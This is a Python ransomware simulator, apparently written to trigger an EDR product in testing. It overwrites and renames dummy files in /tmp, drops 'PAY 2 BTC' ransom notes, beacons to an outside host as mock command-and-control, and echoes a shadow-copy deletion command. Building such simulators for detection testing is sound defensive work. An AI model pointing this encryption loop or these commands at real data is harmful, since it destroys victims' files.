import os
import time
import signal
import sys
import socket
import subprocess

# ==========================================
# RANSOMWARE SIMULATOR (MAIN THREAD)
# ==========================================

print("\n[!] =========================================")
print("[!] THREAT CLASS: RANSOMWARE (ADVANCED TELEMETRY)")
print("[!] PROFILE: SINGLE-THREADED C2 ENCRYPTION CYCLE")
print("[!] =========================================\n")

TARGET_DIR = "/tmp/ransom_target_zone"
os.makedirs(TARGET_DIR, exist_ok=True)

# Generate some dummy files
for i in range(3):
    with open(os.path.join(TARGET_DIR, f"financial_record_{i}.csv"), "w") as f:
        f.write("sensitive,bank,data\n" * 10)

def negotiate_key():
    print("[*] Negotiating RSA keys with Command & Control...")
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(1)
        s.connect(("8.8.8.8", 443)) 
        s.sendall(b"REQUEST_PUBLIC_KEY")
        s.close()
    except:
        pass

def encryption_worker():
    try:
        counter = 0
        while True:
            files = os.listdir(TARGET_DIR)
            
            for filename in files:
                if filename.endswith(".locked"):
                    continue
                    
                filepath = os.path.join(TARGET_DIR, filename)
                
                if os.path.exists(filepath):
                    file_info = os.stat(filepath)
                
                with open(filepath, "rb") as f:
                    data = f.read()
                    
                with open(filepath, "wb") as f:
                    f.write(b"\x99\x88\x77" * (len(data) // 3 + 1))
                
                locked_filepath = filepath + f".locked_{counter}"
                os.rename(filepath, locked_filepath)
                
                os.chmod(locked_filepath, 0o600)
                
                note = os.path.join(TARGET_DIR, f"DECRYPT_FILES_{counter}.txt")
                with open(note, "w") as f:
                    f.write("PAY 2 BTC TO RECOVER YOUR NETWORK.")
                
                counter += 1
                time.sleep(0.1) 
                
    except Exception as e:
        pass

if __name__ == "__main__":
    negotiate_key()
    
    print("[*] Deleting Volume Shadow Copies...")
    subprocess.run(["echo", "vssadmin delete shadows"], shell=True, stdout=subprocess.DEVNULL)
    
    print("[*] Initiating core encryption sequence...")
    print("[*] Watch the Sentinel EDR in the other window...")
    
    try:
        # Running directly in the main process so the EDR kills this exact terminal window!
        encryption_worker()
    except KeyboardInterrupt:
        print("\n[-] Ransomware simulator stopped.")
